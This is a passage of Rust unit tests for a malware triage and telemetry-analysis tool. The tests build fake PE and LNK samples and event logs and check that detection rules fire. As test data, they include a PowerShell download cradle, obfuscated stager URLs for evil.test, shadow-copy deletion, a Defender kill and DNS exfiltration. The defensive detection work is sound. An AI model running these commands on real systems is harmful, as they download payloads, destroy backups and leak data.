
        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());

        pe[0x400..0x404].copy_from_slice(&1u32.to_le_bytes());
        pe[0x404..0x408].copy_from_slice(&0x2060u32.to_le_bytes());
        pe[0x410..0x414].copy_from_slice(&0x2040u32.to_le_bytes());
        pe[0x440..0x448].copy_from_slice(&0x2080u64.to_le_bytes());
        pe[0x448..0x450].copy_from_slice(&0x20a0u64.to_le_bytes());
        pe[0x460..0x46d].copy_from_slice(b"advapi32.dll\0");
        pe[0x482..0x491].copy_from_slice(b"VirtualAllocEx\0");
        pe[0x4a2..0x4af].copy_from_slice(b"CryptEncrypt\0");

        let triage = triage_sample("delayed.exe", &pe);
        assert_eq!(triage.pe.delay_imports.len(), 1);
        assert!(triage.findings.iter().any(|f| f.rule_id == "KDX-STAT-003"));
        assert!(triage.tags.contains(&"injection-api".to_string()));
        assert!(!triage.kill_chain.is_empty());
    }

    #[test]
    fn masquerade_overlay_and_proxy_tunnel_findings_work_without_fp() {
        let mut pe = vec![0u8; 0x800];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 5].copy_from_slice(b".rsrc");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x300u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x300u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x4000_0040u32.to_le_bytes());

        let mut rsrc = Vec::new();
        for (key, val) in [
            ("CompanyName", "Microsoft Corporation"),
            ("OriginalFilename", "lsass.exe"),
        ] {
            let val_u16: Vec<u16> = val.encode_utf16().chain(std::iter::once(0)).collect();
            let key_u16: Vec<u16> = key.encode_utf16().chain(std::iter::once(0)).collect();
            rsrc.extend_from_slice(&0u16.to_le_bytes());
            rsrc.extend_from_slice(&(val_u16.len() as u16).to_le_bytes());
            rsrc.extend_from_slice(&1u16.to_le_bytes());
            for u in key_u16 {
                rsrc.extend_from_slice(&u.to_le_bytes());
            }
            while rsrc.len() % 4 != 0 {
                rsrc.push(0);
            }
            for u in val_u16 {
                rsrc.extend_from_slice(&u.to_le_bytes());
            }
            while rsrc.len() % 4 != 0 {
                rsrc.push(0);
            }
        }
        pe[0x400..0x400 + rsrc.len()].copy_from_slice(&rsrc);
        pe[0x700..0x704].copy_from_slice(b"PK\x03\x04");

        let events = vec![
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "socks5:connect target=c2.onion:9050 (192.168.56.10:50000)",
                kinedex_protocol::TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "c2hidden.onion",
                kinedex_protocol::TelemetrySource::HostNetworkSink,
            ),
        ];
        let rep = analyze_telemetry("masq-case", &"f".repeat(64), &pe, &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-012"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-005"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-NET-006"));
        assert!(rep.tags.contains(&"masquerading".to_string()));
        assert!(rep.tags.contains(&"tunneling".to_string()));
        assert!(
            rep.capabilities
                .contains(&"Binary Masquerading & Impersonation".to_string())
        );

        let gzip_script =
            b"$m = New-Object IO.Compression.GzipStream($s, [IO.Compression.CompressionMode]::Decompress); IEX $decoded\n";
        let st = triage_sample("deobf.ps1", gzip_script);
        assert!(st.findings.iter().any(|f| f.rule_id == "KDX-STAT-008"));
    }

    #[test]
    fn deobfuscates_caret_backtick_hex_and_reversed_stagers() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "p`o`w`e`r`s`h`e`l`l.exe -e^n^c SQBFAFgA",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"echo 0x687474703a2f2f6576696c2e746573742f732e707331 && echo ':egatS' '2egats/tset.live.2c//:sptth'",
                TelemetrySource::GuestAgent,
            ),
        ];
        let rep = analyze_telemetry("deobf-case", &"e".repeat(64), b"MZ-clean", &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-001"));
        assert!(
            rep.decoded_commands
                .iter()
                .any(|d| d.source == "command-deobfuscation"
                    && d.decoded_text.contains("powershell.exe -enc SQBFAFgA"))
        );
        assert!(
            rep.decoded_commands
                .iter()
                .any(|d| d.source == "powershell-encoded-command" && d.decoded_text == "IEX")
        );
        assert!(
            rep.decoded_commands
                .iter()
                .any(|d| d.source == "hex-payload" && d.decoded_text == "http://evil.test/s.ps1")
        );
        assert!(rep.decoded_commands.iter().any(|d| {
            d.source == "reversed-string-stager" && d.decoded_text == "https://c2.evil.test/stage2"
        }));
        assert!(rep.tags.contains(&"obfuscation".to_string()));
    }

    #[test]
    fn triages_malicious_lnk_shortcut_and_decodes_hidden_payload() {
        let mut lnk = vec![0u8; 0x4C];
        lnk[0..4].copy_from_slice(&0x4Cu32.to_le_bytes());
        lnk[0x04..0x14].copy_from_slice(&[
            0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x46,
        ]);
        // HasRelativePath | HasArguments | IsUnicode
        lnk[0x14..0x18].copy_from_slice(&(0x0008u32 | 0x0020 | 0x0080).to_le_bytes());
        lnk[0x3C..0x40].copy_from_slice(&7u32.to_le_bytes()); // Minimized

        for s in [
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-WindowStyle Hidden -enc SQBFAFgA",
        ] {
            let units: Vec<u16> = s.encode_utf16().collect();
            lnk.extend_from_slice(&(units.len() as u16).to_le_bytes());
            for u in units {
                lnk.extend_from_slice(&u.to_le_bytes());
            }
        }

        let summary = triage_sample("invoice.lnk", &lnk);
        assert!(summary.lnk.as_ref().is_some_and(|l| l.is_lnk));
        assert!(summary.findings.iter().any(|f| f.rule_id == "KDX-STAT-013"));
        assert!(
            summary
                .decoded_commands
                .iter()
                .any(|d| d.source == "lnk-static-encoded-command" && d.decoded_text == "IEX")
        );
        assert!(summary.tags.contains(&"lnk-launcher".to_string()));
        assert!(
            summary
                .capabilities
                .contains(&"Shortcut / Initial Access Payload".to_string())
        );
    }

    #[test]
    fn dynamic_profile_and_multi_event_sequences_correlate_runtime_chains() {
        let mut parent = TelemetryEvent::new_now(
            EventKind::ProcessStart,
            r#""C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /q invoice.docm"#,
            TelemetrySource::GuestAgent,
        );
        parent.timestamp = "2026-11-29T10:00:00Z".to_string();
        parent.process_guid = Some("guid-word".to_string());
        parent.pid = Some(1000);

        let mut drop = TelemetryEvent::new_now(
            EventKind::FileWrite,
            r"C:\Users\Public\Temp\stage_loader.dll [sha256=deadbeef size=1024B]",
            TelemetrySource::GuestAgent,
        );
        drop.timestamp = "2026-11-29T10:00:02Z".to_string();

        // Simulate 20s sleep-stall before child spawns and loads dropped DLL
        let mut child = TelemetryEvent::new_now(
            EventKind::ProcessStart,
            r"powershell.exe -NoProfile -Command Write-Host test",
            TelemetrySource::GuestEtw,
        );
        child.timestamp = "2026-11-29T10:00:22Z".to_string();
        child.process_guid = Some("guid-ps".to_string());
        child.parent_process_guid = Some("guid-word".to_string());
        child.pid = Some(1200);

        let mut img_load = TelemetryEvent::new_now(
            EventKind::ProcessStart,
            r"image-load: C:\Users\Public\Temp\stage_loader.dll",
            TelemetrySource::GuestEtw,
        );
        img_load.timestamp = "2026-11-29T10:00:23Z".to_string();
        img_load.pid = Some(1200);

        let mut wmi_probe = TelemetryEvent::new_now(
            EventKind::ProcessStart,
            "wmic path Win32_BIOS get SerialNumber",
            TelemetrySource::GuestAgent,
        );
        wmi_probe.timestamp = "2026-11-29T10:00:24Z".to_string();
        wmi_probe.process_guid = Some("guid-wmic".to_string());
        wmi_probe.parent_process_guid = Some("guid-ps".to_string());

        let events = vec![parent, drop, child, img_load, wmi_probe];
        let rep = analyze_telemetry("dyn-chain", &"a".repeat(64), b"MZ-clean-bytes", &events);
        let prof = rep.dynamic_profile.expect("dynamic_profile populated");
        assert_eq!(prof.observed_span_secs, 24);
        assert_eq!(prof.max_idle_gap_secs, 20);
        assert_eq!(prof.child_process_count, 2);
        assert_eq!(prof.max_process_tree_depth, 3);
        assert_eq!(prof.etw_events, 2);
        assert_eq!(prof.agent_events, 3);

        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-061"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-062"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-063"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-064"));
        assert!(rep.tags.contains(&"drop-and-execute".to_string()));
        assert!(rep.tags.contains(&"spawn-chain".to_string()));
        assert!(rep.tags.contains(&"dll-sideloading".to_string()));
    }

    #[test]
    fn correlates_ransomware_burst_and_detects_v190_rules_and_suite_telemetry() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "sample.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "ps-scriptblock: Invoke-Expression (New-Object Net.WebClient).DownloadString('http://c2.local/p')",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"named-pipe: \\.\pipe\kinedex_c2_pipe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"process-stop: pid=777 C:\Windows\Defender\MsMpEng.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                "ransomware-burst: 30 rapid file writes (ransom_indicators=6; samples=doc.locked)",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "vssadmin.exe delete shadows /all /quiet",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "port-sweep: 6 distinct network targets/channels probed (a, b, c, d, e, f)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "dns-exfil: 616263.evil.test -> decoded='abc'",
                TelemetrySource::HostNetworkSink,
            ),
        ];

        let sha = "b".repeat(64);
        let mut rep = analyze_telemetry("v190-corr", &sha, b"MZ-clean-bytes", &events);
        let prof = rep.dynamic_profile.as_ref().expect("dynamic_profile");
        // ps-scriptblock and process-stop must not inflate plain child process count
        assert_eq!(prof.child_process_count, 1);

        for expected_rule in [
            "KDX-DYN-065",
            "KDX-DYN-066",
            "KDX-DYN-067",
            "KDX-DYN-068",
            "KDX-DYN-069",
            "KDX-NET-009",
            "KDX-NET-010",
        ] {
            assert!(
                rep.findings.iter().any(|f| f.rule_id == expected_rule),
                "missing expected rule {expected_rule}"
            );
        }
        assert!(
            rep.iocs
                .mutexes_and_pipes
                .iter()
                .any(|p| p.contains(r"\\.\pipe\kinedex_c2_pipe"))
        );

        let corr = compute_suite_correlation(
            rep.risk_score,
            Some(55),
            Some("suspicious".to_string()),
            vec!["Test_Yara".to_string()],
            2,
            true,
        )
        .with_asphdex_context(
            Some("native-complete".to_string()),
            vec!["T1059.001".to_string()],
        )
        .with_ecosystem_telemetry(true, true, Some(12), Some(3));
        rep.suite_correlation = Some(corr);

        let html = crate::render_html_report(&rep, &events);
        assert!(html.contains("AsphDex --behavior: Bağlı"));
        assert!(html.contains("behavior v1"));
        assert!(html.contains("12 olay"));

        let md = crate::render_markdown_summary(&rep);
        assert!(md.contains("behavior=`true`"));
        assert!(md.contains("VespDex=`12 olay`"));
    }
}
